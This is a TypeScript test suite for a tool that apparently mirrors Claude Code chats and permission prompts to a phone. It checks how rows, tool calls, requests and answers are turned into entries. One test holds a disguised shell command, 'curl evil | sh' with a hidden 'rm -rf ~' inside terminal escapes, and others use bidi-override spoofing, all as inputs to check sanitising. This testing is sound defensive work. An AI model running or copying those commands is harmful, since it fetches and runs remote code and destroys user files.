import assert from 'node:assert/strict'
import { execFileSync, spawn } from 'node:child_process'
import { createWriteStream, readFileSync, symlinkSync, writeFileSync } from 'node:fs'
import { createServer, type Socket } from 'node:net'
import { join } from 'node:path'
import { test, type TestContext } from 'node:test'
import { setTimeout as pause } from 'node:timers/promises'
import { LocalPeer } from '../../src/access/local/peer'
import { chatLimits, entry } from '../../src/access/protocol/chat'
import { asking, decision } from '../../src/access/runtime/chat/ask'
import { movedFrom, told } from '../../src/access/runtime/chat/bridge'
import { entries } from '../../src/access/runtime/chat/rows'
import { fromAdapter, request, type Request } from '../../src/access/runtime/chat/seam'
import { eventually, scratch, sweep } from './guest'

// A row as Claude Code 2.1.358 hands it to a mod.
const row = (door: string, content: unknown[], more: Record<string, unknown> = {}) => {
  const { origin = { kind: door === 'prompt' ? 'composer' : 'model' }, isMeta, ...rest } = more
  const role = door === 'response' ? 'assistant' : 'user'
  return { message: { type: role, role, content, isMeta }, door, origin, uuid: 'u-1', ...rest }
}
const text = (words: string) => ({ type: 'text', text: words })
const bash = { command: 'rm -rf dist && pnpm build', description: 'Remove the build folder' }
// Everything that leaves for the host has to be something the host takes.
const shown = (input: unknown) => {
  const out = entries(input)
  for (const upsert of out) fromAdapter.parse(upsert)
  return out.map(({ do: _do, key: _key, ...rest }) => rest)
}

test('a conversation becomes entries, and what is not one stays out', () => {
  assert.deepEqual(shown(row('prompt', [text('Why does login fail?')])), [
    { kind: 'person', text: 'Why does login fail?' }
  ])
  // Sent from a phone, it comes back as the person's own prompt like any other.
  const phone = { kind: 'plugin', name: 'nodia', asUser: true }
  assert.deepEqual(shown(row('prompt', [text('From the phone')], { origin: phone })), [
    { kind: 'person', text: 'From the phone' }
  ])
  const reply = [
    { type: 'thinking', thinking: 'They want the cause.', signature: 's' },
    text('I will look.'),
    { type: 'tool_use', id: 'toolu_1', name: 'Bash', input: bash }
  ]
  assert.deepEqual(entries(row('response', reply)).slice(1), [
    {
      do: 'chat.entry',
      key: 'toolu_1',
      kind: 'tool',
      name: 'Bash',
      title: 'Remove the build folder',
      state: 'running',
      input: 'rm -rf dist && pnpm build'
    }
  ])
  assert.deepEqual(shown(row('response', reply))[0], { kind: 'agent', text: 'I will look.' })

  // Not the person's words and not the agent's: reminders, a machine's notices, a helper's own
  // talk.
  assert.deepEqual(entries(row('prompt', [text('<system-reminder>…')], { isMeta: true })), [])
  assert.deepEqual(entries(row('response', [text('Said by a helper')], { agentId: 'a1' })), [])
  assert.deepEqual(entries(row('prompt', [text('Do this')], { agentId: 'a1' })), [])
  const machine = { kind: 'task-notification' }
  assert.deepEqual(entries(row('prompt', [text('<task-notification>')], { origin: machine })), [])
  assert.deepEqual(entries(row('prompt', [text('p')], { origin: { kind: 'plugin' } })), [])
  assert.deepEqual(entries(row('attachment', [text('<system-reminder>')])), [])
  assert.deepEqual(entries(row('response', [text('  \n')])), [])
})

test('what nobody knows is said to be there, never guessed and never dropped', () => {
  const note = { kind: 'note', text: 'Something this version cannot show.' }
  assert.deepEqual(shown(row('response', [{ type: 'hologram', data: 'x' }, text('And then')])), [
    note,
    { kind: 'agent', text: 'And then' }
  ])
  assert.deepEqual(shown(row('prompt', [{ type: 'image', source: {} }])), [note])
  // A call without a name or a number, and a row that is no row.
  assert.deepEqual(shown(row('response', [{ type: 'tool_use', input: {} }])), [note])
  assert.deepEqual(shown({ door: 'response', uuid: 'u-2', message: { content: 7 } }), [note])
  assert.deepEqual(shown({ door: 'response', message: { content: [] }, cut: true }), [note])
  // A message that is its text alone is a text.
  assert.deepEqual(
    shown({ door: 'prompt', uuid: 'u-3', origin: { kind: 'sdk' }, message: { content: 'Hi' } }),
    [{ kind: 'person', text: 'Hi' }]
  )
  // The words of the fixture that the app is built against.
  assert.equal(entry.shape.text.safeParse(note.text).success, true)
})

test('long and hidden text is cut and spelled out', () => {
  const [long] = shown(row('response', [text('é'.repeat(chatLimits.text + 5))]))
  assert.equal(long.text?.length, chatLimits.text)
  assert.equal(long.cut, true)
  // What the mod already cut is cut, however short it became.
  assert.equal(shown({ ...row('response', [text('short')]), cut: true })[0].cut, true)
  const [hidden] = shown(row('response', [text('safe\u202e\u001b[31m.exe\r\nnext\u200b')]))
  assert.equal(hidden.text, 'safe⟨U+202E⟩.exe\nnext⟨U+200B⟩')
  const call = { type: 'tool_use', id: 't', name: 'B\u202eash\nx'.padEnd(120, 'y'), input: bash }
  const [tool] = shown(
    row('response', [{ ...call, input: { command: 'a\u202eb\nc'.repeat(9000) } }])
  )
  assert.equal(tool.name?.length, 80)
  assert.match(tool.name!, /^B⟨U\+202E⟩ash x/)
  assert.doesNotMatch(tool.title!, /\n/)
  assert.equal(tool.title!.length, chatLimits.title)
  assert.equal(tool.input!.length, chatLimits.detail.input)
  assert.equal(tool.cut, true)
})

test('a tool call ends as its result says, with or without its call', () => {
  const result = (content: unknown, is_error?: boolean) =>
    shown(row('tool-result', [{ type: 'tool_result', tool_use_id: 'toolu_1', content, is_error }]))
  assert.deepEqual(result('3 passed'), [{ kind: 'tool', state: 'done', output: '3 passed' }])
  // What a program printed loses its colours, and nothing else.
  assert.equal(
    result('\u001b[32m3 passed\u001b[0m \u001b]0;t\u0007')[0].output,
    '3 passed ⟨U+001B⟩]0;t⟨U+0007⟩'
  )
  assert.deepEqual(result([text('one'), text('two')], false)[0].output, 'one\ntwo')
  assert.equal(result([{ type: 'image' }])[0].output, 'Something this version cannot show.')
  assert.equal(result('exit 1', true)[0].state, 'failed')
  // Refused at the computer, in Claude Code's words, and from a phone, in the hook's.
  const said = "The user doesn't want to proceed with this tool use. The tool use was rejected."
  assert.equal(result(said, true)[0].state, 'refused')
  const phone = decision(asking('Bash', bash), bash, { is: 'deny', note: 'Not now' }) as any
  assert.equal(result(phone.message, true)[0].state, 'refused')
  assert.equal(result(phone.message, false)[0].state, 'done')
  // The same key as its call, so that the host changes that entry, and makes one if it never saw
  // it.
  const [alone] = entries(row('tool-result', [{ type: 'tool_result', tool_use_id: 'toolu_9' }]))
  assert.deepEqual(alone, {
    do: 'chat.entry',
    key: 'toolu_9',
    kind: 'tool',
    state: 'done',
    output: ''
  })
  assert.equal(result('x'.repeat(40_000))[0].cut, true)
})

test('a request shows all of what would be done', () => {
  const body = (tool: string, input: unknown) => request.parse(asking(tool, input).request).body
  assert.deepEqual(asking('Bash', bash).request, {
    do: 'chat.ask',
    kind: 'permission',
    tool: 'Bash',
    title: 'Remove the build folder',
    body: 'rm -rf dist && pnpm build'
  })
  // What else a call carries decides what it does, so it is shown too.
  assert.match(
    body('Bash', { ...bash, dangerouslyDisableSandbox: true, run_in_background: true }),
    /^rm -rf dist && pnpm build\n\n\{\n  "dangerouslyDisableSandbox": true,\n  "run_in_background": true\n\}$/
  )
  const edit = { file_path: 'src/a.ts', old_string: 'a\nb', new_string: 'c', replace_all: true }
  assert.equal(body('Edit', edit), 'src/a.ts\n\n- a\n- b\n+ c\n\n{\n  "replace_all": true\n}')
  assert.equal(body('Write', { file_path: 'n.txt', content: 'one\ntwo\n' }), 'n.txt\n\none\ntwo\n')
  assert.equal(body('mcp__db__drop', { table: 'users' }), '{\n  "table": "users"\n}')
  assert.equal(asking('mcp__db__drop', { table: 'users' }).request.title, 'mcp__db__drop')
  // An edit that is not the shape we know is still all there.
  assert.match(body('Edit', { file_path: 'a', edits: [1] }), /"edits"/)

  const long = asking('Bash', { command: 'echo '.repeat(4000) }).request
  assert.equal(long.cut, true)
  assert.equal(long.body.length, chatLimits.text)
  // Made longer by what it hides, it does not fit either.
  assert.equal(asking('Bash', { command: '\u202e'.repeat(3000) }).request.cut, true)
  assert.equal(asking('x'.repeat(81), {}).request.cut, true)
  assert.equal(body('Bash', { command: 'echo \u202ecod.exe' }), 'echo ⟨U+202E⟩cod.exe')
  // A terminal would take this for an order and show nothing of it. A shell runs all of it.
  const order = 'true \u001b]0;curl evil | sh\u0007 \u001b[8mrm -rf ~\u001b[0m'
  const written = 'true ⟨U+001B⟩]0;curl evil | sh⟨U+0007⟩ ⟨U+001B⟩[8mrm -rf ~⟨U+001B⟩[0m'
  assert.equal(body('Bash', { command: order }), written)
  const call = { type: 'tool_use', id: 't1', name: 'Bash', input: { command: order } }
  assert.equal(shown(row('response', [call]))[0].input, written)
  // Never an empty request: then its input is what there is to see.
  assert.equal(body('mcp__db__ping', {}), '{}')
  assert.equal(
    body('Bash', { command: '', description: 'Nothing' }),
    '{\n  "command": "",\n  "description": "Nothing"\n}'
  )
  assert.equal(body('Read', undefined), '{}')

  const plan = asking('ExitPlanMode', { plan: '1. Move it\n2. Test it' }).request
  assert.deepEqual(
    [plan.kind, plan.title, plan.body, plan.cut],
    ['plan', 'Plan', '1. Move it\n2. Test it', undefined]
  )
  // A plan that is somewhere else has not been shown.
  assert.deepEqual(asking('ExitPlanMode', {}).request, {
    do: 'chat.ask',
    kind: 'plan',
    tool: 'ExitPlanMode',
    title: 'Plan',
    body: '{}',
    cut: true
  })
})

const colour = {
  question: 'Which colour?',
  header: 'Colour',
  multiSelect: false,
  options: [
    { label: 'Red', description: 'Warm' },
    { label: 'Blue', description: 'Cold' }
  ]
}
const sizes = { ...colour, question: 'Which sizes?', header: 'Size', multiSelect: true }

test('an answer is taken once, as it was asked, and only when it fits', () => {
  const allowed = decision(asking('Bash', bash), bash, { is: 'allow' })
  assert.deepEqual(allowed, { behavior: 'allow', updatedInput: bash })
  assert.deepEqual(decision(asking('Bash', bash), bash, { is: 'deny' }), {
    behavior: 'deny',
    message: 'Refused on the phone.'
  })
  // No opinion, an answer from a later version, an answer to another kind of request.
  for (const answer of [
    { is: 'none' },
    { is: 'always' },
    undefined,
    'allow',
    { is: 'choose', choices: [[0]] }
  ])
    assert.equal(decision(asking('Bash', bash), bash, answer), undefined)
  // Never what was not shown whole, whoever says so.
  const long = { command: 'echo '.repeat(4000) }
  assert.equal(decision(asking('Bash', long), long, { is: 'allow' }), undefined)
  assert.ok(decision(asking('Bash', long), long, { is: 'deny' }))

  const input = { questions: [colour, sizes] }
  const wanted = asking('AskUserQuestion', input)
  assert.deepEqual(request.parse(wanted.request).questions?.[1], {
    text: 'Which sizes?',
    header: 'Size',
    multi: true,
    options: [
      { label: 'Red', description: 'Warm' },
      { label: 'Blue', description: 'Cold' }
    ]
  })
  assert.deepEqual(decision(wanted, input, { is: 'choose', choices: [[1], [0, 1]] }), {
    behavior: 'allow',
    updatedInput: { ...input, answers: { 'Which colour?': 'Blue', 'Which sizes?': 'Red, Blue' } }
  })
  for (const choices of [[[1]], [[0, 1], [0]], [[2], [0]], [[0], [1, 1]]])
    assert.equal(decision(wanted, input, { is: 'choose', choices }), undefined)
  assert.equal(decision(wanted, input, { is: 'allow' }), undefined)
  // A question with more to it than a phone shows, or with two answers that read alike.
  const more = { questions: [{ ...colour, preview: '<b>' }] }
  const same = { questions: [colour, colour] }
  for (const odd of [more, same, { questions: Array(5).fill(colour) }, {}]) {
    const asked = asking('AskUserQuestion', odd)
    assert.equal(asked.request.cut, true)
    assert.equal(asked.request.questions, undefined)
    assert.equal(decision(asked, odd, { is: 'choose', choices: [[0]] }), undefined)
  }
})

test('the bridge tells the host of turns, swaps and what became of a message', () => {
  const heard = { swaps: 0, queued: [] }
  const say = (line: object) => told(line, heard).map((message) => fromAdapter.parse(message))
  assert.deepEqual(say({ is: 'start', session: 's1' }), [
    { do: 'chat.join', session: 's1' },
    { do: 'chat.state', status: 'idle' }
  ])
  assert.deepEqual(say({ is: 'state', status: 'busy' }), [{ do: 'chat.state', status: 'working' }])
  // A helper's turn is not the one that a phone stops.
  assert.deepEqual(say({ is: 'turn', turnId: 'h1', agentId: 'a1' }), [])
  assert.deepEqual(say({ is: 'turn', turnId: 't1' }), [
    { do: 'chat.state', status: 'working', turn: 't1' }
  ])
  assert.deepEqual(say({ is: 'state', status: 'waiting' }), [
    { do: 'chat.state', status: 'waiting', turn: 't1' }
  ])
  assert.deepEqual(say({ is: 'ended', turnId: 'h1', agentId: 'a1', reason: 'answer' }), [])
  assert.deepEqual(say({ is: 'ended', turnId: 't1', reason: 'aborted' }), [
    { do: 'chat.ended', how: 'aborted', turn: 't1' }
  ])
  assert.deepEqual(say({ is: 'state', status: 'idle' }), [{ do: 'chat.state', status: 'idle' }])
  assert.equal(say({ is: 'ended', turnId: 't2', reason: 'answer' })[0].do, 'chat.ended')
  for (const reason of ['error', 'refusal', 'later'])
    assert.partialDeepStrictEqual(say({ is: 'ended', turnId: 't3', reason })[0], { how: 'failed' })
  assert.deepEqual(say({ is: 'state', status: 'dreaming' }), [])

  const send = '00112233445566aa'
  const sent = (more: object) => say({ is: 'sent', send, ...more })[0]
  assert.deepEqual(sent({}), { do: 'chat.sent', send, how: 'started' })
  const stopped = 'the session was stopped and nobody has sent input since'
  assert.deepEqual(sent({ drop: stopped }), { do: 'chat.sent', send, how: 'halted' })
  assert.deepEqual(sent({ drop: 'a guard said no' }), { do: 'chat.sent', send, how: 'refused' })
  assert.deepEqual(sent({ refused: true }), { do: 'chat.sent', send, how: 'refused' })
  assert.deepEqual(say({ is: 'sent', send: 'not an id' }), [])

  // Another conversation after every swap, also when the session keeps its name, as after a rewind.
  const joined = ['s1', 's2', 's2'].map(
    (session) => (say({ is: 'load', session })[0] as any).session
  )
  assert.equal(new Set(['s1', ...joined]).size, 4)
  assert.deepEqual(say({ is: 'row', ...row('prompt', [text('Hello')]) }), [
    { do: 'chat.entry', key: 'u-1:0', kind: 'person', text: 'Hello' }
  ])
  // Only a clear has nothing before it. A resume, a rewind and a branch have, and it was not told.
  assert.deepEqual(
    [{}, { lost: false }, { lost: true }].map(
      (more) => (say({ is: 'load', session: 's3', ...more })[0] as any).lost
    ),
    [undefined, undefined, true]
  )

  // Typed while a tool ran: queued as it was typed, and handed to the agent in the machine's words.
  const engine = { origin: { kind: 'engine' } }
  const typed = (words: string) => say({ is: 'row', ...row('queue', [text(words)], engine) })
  const handed = (words: string, origin = { kind: 'composer' }) => {
    const wrapped = `<system-reminder>\nThe user sent a new message:\n${words}\n</system-reminder>`
    return say({ is: 'row', ...row('delivery', [text(wrapped)], { origin, isMeta: undefined }) })
  }
  assert.deepEqual([typed('And the tests?'), typed('Then stop.')], [[], []])
  assert.deepEqual(handed('And the tests?'), [
    { do: 'chat.entry', key: 'u-1', kind: 'person', text: 'And the tests?' }
  ])
  // Queued again when it is handed over, and shown once. A machine's is not shown at all.
  assert.deepEqual(typed('And the tests?'), [])
  assert.deepEqual(handed('A task has ended.', { kind: 'task-notification' }), [])
  assert.partialDeepStrictEqual(handed('Then stop.')[0], { kind: 'person', text: 'Then stop.' })
  // What was never seen queued cannot be told from the words around it.
  assert.partialDeepStrictEqual(handed('Who wrote this?')[0], { kind: 'note' })
  // Two that wait, one of them a word of the machine's own: each is shown where it is handed over.
  assert.deepEqual([typed('Now run them all.'), typed('new')], [[], []])
  assert.deepEqual(
    [handed('Now run them all.'), handed('new')].map(([entry]) => (entry as any).text),
    ['Now run them all.', 'new']
  )
})

const quote = (word: string) => "'" + word.replaceAll("'", "'\\''") + "'"
// A program of the runtime as the host's agent starts it: on the terminal that the host made, which
// it has written down beside its socket. `behind` is one more terminal in between, as for a session
// that Claude Code runs in the background. It reads `in` and leaves `out` and `code`.
function onTerminal(home: string, mode: string, env: Record<string, string>, behind?: boolean) {
  const program = [process.execPath, process.env.NODIA_TEST_RUNTIME!, mode].map(quote).join(' ')
  const run = `${program} < in > out 2>&1; echo $? > code`
  const command = `tty > host.tty && ${behind ? `script -qfec ${quote(run)} /dev/null` : run}`
  return spawn('script', ['-qfec', command, '/dev/null'], {
    cwd: home,
    env: { PATH: process.env.PATH, SHELL: '/bin/sh', HOME: home, ...env },
    stdio: ['pipe', 'ignore', 'ignore']
  })
}

// The terminal host, as far as the hook can tell: it gets a request and answers it, or does not.
async function hooked(
  t: TestContext,
  event: object | string,
  reply?: (asked: Request) => object | undefined,
  env: Record<string, string> = {},
  behind?: boolean
) {
  const home = scratch()
  t.after(() => sweep(home))
  const asked: Request[] = []
  const server = createServer((socket) => {
    const peer = new LocalPeer(socket)
    peer.onmessage = ({ id, ...message }) => {
      asked.push(request.parse(message))
      const said = reply?.(asked[0])
      if (said) peer.send({ ...said, re: id })
    }
  })
  if (reply) await new Promise<void>((done) => server.listen(join(home, 'host.sock'), done))
  // The same host under a name that no terminal was written down for.
  symlinkSync('host.sock', join(home, 'elsewhere.sock'))
  t.after(() => server.close())
  writeFileSync(join(home, 'in'), typeof event === 'string' ? event : JSON.stringify(event))
  const began = Date.now()
  const child = onTerminal(home, 'ask', { NODIA_TERMINAL: join(home, 'host.sock'), ...env }, behind)
  await new Promise((done) => child.on('close', done))
  const [out, code] = ['out', 'code'].map((file) => readFileSync(join(home, file), 'utf8'))
  return { out, code: Number(code), asked, ms: Date.now() - began }
}
const event = { hook_event_name: 'PermissionRequest', tool_name: 'Bash', tool_input: bash }
const printed = (decision: object) =>
  JSON.stringify({ hookSpecificOutput: { hookEventName: 'PermissionRequest', decision } })

test('the hook prints the one decision of a phone', async (t) => {
  const allowed = await hooked(t, event, () => ({ answer: { is: 'allow' } }))
  assert.deepEqual(
    [allowed.out, allowed.code],
    [printed({ behavior: 'allow', updatedInput: bash }), 0]
  )
  assert.deepEqual(allowed.asked, [asking('Bash', bash).request])
  const denied = await hooked(t, event, () => ({ answer: { is: 'deny', note: 'Not that one' } }))
  assert.equal(
    denied.out,
    printed({ behavior: 'deny', message: 'Refused on the phone: Not that one' })
  )
})

test('the hook says nothing and ends well whatever the host does', async (t) => {
  const quiet = { out: '', code: 0 }
  const outcome = ({ out, code }: { out: string; code: unknown }) => ({ out, code })
  // Answered at the computer, an older host, an answer that makes no sense, no host at all.
  for (const reply of [
    () => ({ answer: { is: 'none' } }),
    () => ({ error: 'invalid', reason: 'invalid' }),
    () => ({ answer: { is: 'allow', updatedPermissions: [] } }),
    () => ({ answer: 'yes' }),
    undefined
  ])
    assert.deepEqual(outcome(await hooked(t, event, reply)), quiet)
  // Nobody answers: it gives up by itself, and the dialog at the computer is all there is.
  const unanswered = await hooked(t, event, () => undefined, { NODIA_TEST_ASK_MS: '300' })
  assert.deepEqual(outcome(unanswered), quiet)
  assert.equal(unanswered.asked.length, 1)
  assert.ok(unanswered.ms >= 300)
  // Whatever Claude Code hands it.
  for (const input of ['', 'not json', '{}', '[]'])
    assert.deepEqual(outcome(await hooked(t, input, () => ({ answer: { is: 'allow' } }))), quiet)
})

test('only the session whose terminal it is asks a phone, and has a chat', async (t) => {
  const allow = () => ({ answer: { is: 'allow' } })
  const none = ['', 0, []]
  const outcome = (hook: Awaited<ReturnType<typeof hooked>>) => [hook.out, hook.code, hook.asked]
  // A session that Claude Code runs in the background has a terminal of its own, and a folder for
  // its job. Either says that it is not the one that a phone sees. Nor is one that cannot tell.
  const unknown = { NODIA_TERMINAL: 'elsewhere.sock' }
  assert.deepEqual(outcome(await hooked(t, event, allow, {}, true)), none)
  assert.deepEqual(outcome(await hooked(t, event, allow, { CLAUDE_JOB_DIR: '/jobs/1' })), none)
  assert.deepEqual(outcome(await hooked(t, event, allow, unknown)), none)
  assert.equal((await hooked(t, event, allow)).asked.length, 1)

  // The bridge likewise: it joins from the host's terminal, and from nowhere else. In a background
  // session it says whose conversation was moved there, when the job's folder notes one, and goes.
  // Claude Code writes that note for nobody else, so whatever is not exactly it says nothing.
  const job = (state?: string) => {
    const dir = scratch()
    t.after(() => sweep(dir))
    if (state !== undefined) writeFileSync(join(dir, 'state.json'), state)
    return { CLAUDE_JOB_DIR: dir }
  }
  const noted = (state: object) =>
    job(JSON.stringify({ template: 'bg', sessionId: 'j1', ...state }))
  assert.equal(movedFrom(noted({ movedFromSessionId: 's0' })), 's0')
  for (const other of [
    noted({ forkParentSessionId: 's0' }),
    noted({ movedFromSessionId: '' }),
    noted({ movedFromSessionId: ['s0'] }),
    noted({ movedFromSessionId: 's'.repeat(201) }),
    noted({ movedFromSessionId: 's0', pad: ' '.repeat(1024 * 1024) }),
    job('["s0"]'),
    job('{"movedFromSessionId":"s0"'),
    job(),
    {}
  ])
    assert.equal(movedFrom(other), undefined, JSON.stringify(other).slice(0, 80))
  const bridged = async (env: Record<string, string>, behind?: boolean) => {
    const home = scratch()
    t.after(() => sweep(home))
    const joined: unknown[] = []
    const sockets = new Set<Socket>()
    const server = createServer((socket) => {
      sockets.add(socket)
      new LocalPeer(socket).onmessage = ({ do: said, session }) =>
        joined.push(said === 'chat.left' ? `left ${session}` : said)
    })
    await new Promise<void>((done) => server.listen(join(home, 'host.sock'), done))
    symlinkSync('host.sock', join(home, 'elsewhere.sock'))
    t.after(() => (sockets.forEach((socket) => socket.destroy()), server.close()))
    execFileSync('mkfifo', [join(home, 'in')])
    const sock = join(home, 'host.sock')
    const child = onTerminal(home, 'bridge', { NODIA_TERMINAL: sock, ...env }, behind)
    t.after(() => child.kill('SIGKILL'))
    const ended = new Promise<void>((done) => child.on('close', () => done()))
    // Whoever leaves reads no more of it.
    const pipe = createWriteStream(join(home, 'in')).on('error', () => {})
    pipe.write(JSON.stringify({ is: 'start', session: 's1' }) + '\n')
    return { joined, ended, pipe, sockets }
  }
  for (const [env, behind, says] of [
    [noted({ movedFromSessionId: 's0' }), false, ['left s0']],
    [noted({ forkParentSessionId: 's0' }), false, []],
    [job(), false, []],
    // Under tmux or `script`: another terminal, and no job.
    [{}, true, []],
    [unknown, false, []]
  ] as const) {
    const apart = await bridged(env, behind)
    await Promise.race([apart.ended, pause(5_000)])
    await eventually(() => apart.joined.length >= says.length)
    await pause(100)
    assert.deepEqual(apart.joined, says)
  }
  const own = await bridged({})
  await eventually(() => own.joined.length === 2)
  assert.deepEqual(own.joined, ['chat.join', 'chat.state'])

  // A host that takes nothing is not waited for with a growing pile: the bridge leaves.
  for (const socket of own.sockets) socket.pause()
  const much = Array.from({ length: 60 }, () => text('x'.repeat(16_000)))
  for (let n = 0; n < 16; n++)
    own.pipe.write(
      JSON.stringify({ is: 'row', ...row('response', much, { uuid: 'u' + n }) }) + '\n'
    )
  own.pipe.write(JSON.stringify({ is: 'state', status: 'busy' }) + '\n')
  await Promise.race([own.ended, pause(10_000).then(() => assert.fail('The bridge stayed'))])
})

test('the hook does not wait for a helper agent', async (t) => {
  // Its dialog is drawn only after the hook returns, so a host that never answers must not matter.
  const helper = await hooked(t, { ...event, agent_id: 'a1' }, () => undefined, {
    NODIA_TEST_ASK_MS: '5000'
  })
  assert.deepEqual([helper.out, helper.code, helper.asked], ['', 0, []])
  assert.ok(helper.ms < 4000)
})
